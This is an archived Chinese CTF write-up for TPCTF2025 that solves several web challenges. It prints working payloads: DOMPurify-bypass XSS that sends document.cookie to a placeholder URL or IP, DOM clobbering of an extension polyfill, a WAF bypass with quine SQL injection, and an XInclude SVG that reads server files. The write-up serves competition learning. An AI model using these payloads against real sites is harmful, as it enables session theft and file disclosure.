---
title: TPCTF2025 WriteUp
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/03/tpctf2025-writeup
published_at: '2025-03-13'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- XSS
- DOMpurify
- imagemagick
- URL parsers disagree
summary: 哈哈XSS大赛,什么MISC真不熟谢谢(已切割)
license: 版权归原作者所有
content_hash: sha256:30e46a8e12608bf9112e6869d10731fa3e6ca666461a23b3336ce8dbb367e383
---

> **原文标题**：TPCTF2025 WriteUp
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/03/tpctf2025-writeup>
> **发布日期**：2025-03-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

哈哈XSS大赛,什么MISC真不熟谢谢(已切割)

先都贴一下出题人题解

<https://mivik.moe/2025/solution/tpctf-2025/>

<https://ouuan.moe/post/2025/03/tpctf-2025>

# WEB

## baby layout

简单看了一下 DOMPurify 的过滤条件,然后我们需要把 content 的内容注入

```js
const sanitizedContent = DOMPurify.sanitize(content);
const body = layout.replace(/\{\{content\}\}/g, () => sanitizedContent);

const sanitizedLayout = DOMPurify.sanitize(layout);
```

一种解决方案是将 `{{content}}` 放在属性内,并在内部有效负载中关闭引号

```html
<img src="{{content}}">

" onerror="fetch('{YOUR_URL}'+document.cookie)
```

然后看这个[文章](https://mizu.re/post/exploring-the-dompurify-library-hunting-for-misconfigurations#bad-usage-not-enough-context)可以知道还可以关闭 `<textarea>`

![image.png](./images/01.webp)

```html
<textarea>{{content}}</textarea>

<div id="</textarea><img src=x onerror=fetch('{YOUR_URL}'+document.cookie)>"></div>
```

## safe layout

这题多了过滤,这题的非预期可以像上面那篇[文章](https://mizu.re/post/exploring-the-dompurify-library-hunting-for-misconfigurations#dangerous-allow-lists)写的一样因为没有禁止 `data` 和 `aria` 属性

![image.png](./images/02.webp)

```js
const sanitizedContent = DOMPurify.sanitize(content, { ALLOWED_ATTR: [] });

const sanitizedLayout = DOMPurify.sanitize(layout, { ALLOWED_ATTR: [] });
```

于是最后的 poc 可以这么写

```html
<svg data-type="{{content}}"></svg>

" onload="fetch('{YOUR_URL}'+document.cookie)
```

## safe layout revenge

这题就很完整的进行了很多的限制,然后我们可以在 [Dom-Explorer](https://yeswehack.github.io/Dom-Explorer) 里面进行测试查看DOMPurify 输出,这题我们需要在不使用属性的情况下获取恶意标签,通常恶意标签将被删除或转义,但我们可以在 `<style>` 中获取未转义的尖括号,但在DOMPurify 中 `<style>` 中的任何 HTML 标签都将被过滤。但正则表达式仅检查 `/<[/\w]/` ，因此 `<{{content}}` 不会被过滤就可用于获取恶意标签,这里 payload 里内联嵌套标签被使用了两次,第一次是关闭 `<style>` 标签，然后是创建 `<img>` 标签(这里有多种方法,就是要能想到用 `<{{content}}` 就行)

```js
const sanitizedContent = DOMPurify.sanitize(content, {
  ALLOWED_ATTR: [],
  ALLOW_ARIA_ATTR: false,
  ALLOW_DATA_ATTR: false,
});

const sanitizedLayout = DOMPurify.sanitize(layout, {
  ALLOWED_ATTR: [],
  ALLOW_ARIA_ATTR: false,
  ALLOW_DATA_ATTR: false,
});
```

最后 payload 如下

```html
a<style>{{content}}<{{content}}</style>

img src onerror=fetch(`{YOUR_URL}/`+document.cookie) <style></style>
```

也可以这么写

```html
{ "layout": "s<style><{{content}}/style><<{{content}}script>location.href=\"http://xxx.xxx.xxx.xxx:xxxx?flag=\"+document.cookie;<{{content}}/script>test</style>" }

{ "content": "", "layoutId": 2 }
```

![image.png](./images/03.webp)

![image.png](./images/04.webp)

## Are you incognito?

这题要点是机器人运行的是 Chormium 但是拓展使用 browser 而不是 chrome 来访问拓展 API,它使用 `webextension-polyfill` 来提供 `browser` 下的 API。如果我们修改 `browser` 对象就可以通过检查。我们不能直接创建 `JavaScript` 变量因为网页和内容脚本分别运行 `JavaScript`,但我们可以使用 [DOM clobbering](https://domclob.xyz/) 来做到这一点,我们需要 `browser.runtime.id` 来通过 `webextension-polyfill` 中的检查，然后需要 `browser.extension.inIncognitoContext` 来过 check , payload 如下

```html
<form id="browser" name="runtime"></form>
<form id="browser" name="extension">
  <input name="inIncognitoContext">
</form>
```

也可以创建一个全局变量 `exports` 而不是用 `browser.runtime.id` 来通过 `babel-transform-to-umd-module.js` 中的[检查](https://github.com/mozilla/webextension-polyfill/blob/6a42cbeaf637ba3f1283bdcdd657afd06454ca55/scripts/babel-transform-to-umd-module.js#L7)

## supersqli

拿到源码后查看发现其实黑名单写的很多,然后我们主要看下这两个部分的代码

```python
def flag(request:HttpRequest):
if request.method != 'POST':
    return HttpResponse('Welcome to TPCTF 2025')
username = request.POST.get('username')
if username != 'admin':
    return HttpResponse('you are not admin.')
password = request.POST.get('password')
users:AdminUser = AdminUser.objects.raw("SELECT * FROM blog_adminuser WHERE username='%s' and password ='%s'" % (username,password))
try:
    assert password == users[0].password
    return HttpResponse(os.environ.get('FLAG'))
except:
    return HttpResponse('wrong password')
```

```go
var sqlInjectionPattern = regexp.MustCompile(\`(?i)(union.\*select|select.\*from|insert.\*into|update.\*set|delete.\*from|drop\s+table|--|#|\\\*\\/|\\/\\\*)\`)

var rcePattern = regexp.MustCompile(\`(?i)(\b(?:os|exec|system|eval|passthru|shell\_exec|phpinfo|popen|proc\_open|pcntl\_exec|assert)\s\*\\(.+\\))\`)

var hotfixPattern = regexp.MustCompile(\`(?i)(select)\`)
```

然后简单的看了 waf 的源码其实主要是一个代理和 WAF,经过检测后将合法请求转发到后端服务,然后这里的服务卡了很久不知道怎么 bypass,最后可以用这个[文章](<https://www.geekby.site/2022/03/waf-bypass/> 里面的 `multipart/form-data` 来绕过,然后再看代码发现限制为 admin,那这里我们可以想到用 quine 注入(输入的sql语句与要输出的一致),最后 payload 如下

```sql
1' union select 1,2,replace(replace('1" union select 1,2,replace(replace("#",char(34),char(39)),char(35),"#")-- ',char(34),char(39)),char(35),'1" union select 1,2,replace(replace("#",char(34),char(39)),char(35),"#")-- ')--
```

![image.png](./images/05.webp)

## thumbor1

这题首先我们先进 docker 里面拿一下源码,然后就可以到各种 IDE 进行一下审计,然后这里我们主要看看 engine 和 handler 文件夹,然后可以在这里找到一些路由和 imagemagick

![image.png](./images/06.webp)

然后其实这里也可以直接看 readme.md 可以得到 `/thumbor/unsafe/450x/` 的路由(这里多少 x 是对图片的大小处理)

![image.png](./images/07.webp)

然后尝试后发现这里可以像 SSRF 一样去加载外面的图片资源,然后再搜索 imagemagick 的漏洞发现存在 `Arbitrary File Read` 那就去 github 找 [POC](https://github.com/vulhub/vulhub/tree/master/imagemagick/CVE-2022-44268),但是这里可能是 parse 存在问题于是我们用另一个办法读取 flag

```bash
identify --verbose flag.png
print(bytes.fromhex(xxxx))
```

![image.png](./images/08.webp)

![image.png](./images/09.webp)

## thumbor2

虽然这里 dockerfile 看着多了一个 imagemagick,但是这题的考点在这篇[文章](https://www.canva.dev/blog/engineering/when-url-parsers-disagree-cve-2023-38633/),在测试的时候也能知道是用 librsvg 将 svg 转换为 png (当时也没想到为什么不去直接搜转换的),然后这里 Xinclude 就存在了漏洞,最后的payload 如下(这里文件为 txt 的还是 svg 的其实都可以因为只检测 `<svg>` 的标签)

```
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<svg width="3000" height="3000" xmlns:xi="http://www.w3.org/2001/XInclude">
   <rect width="3000" height="3000" style="fill:rgb(255,255,255);" />
   <text x="0" y="1500" font-size="100">
     <xi:include href=".?../../../../../../../../flag" parse="text"
encoding="UTF-8">
       <xi:fallback>file not found</xi:fallback>
     </xi:include>
   </text>
</svg>
```

![image.png](./images/10.webp)
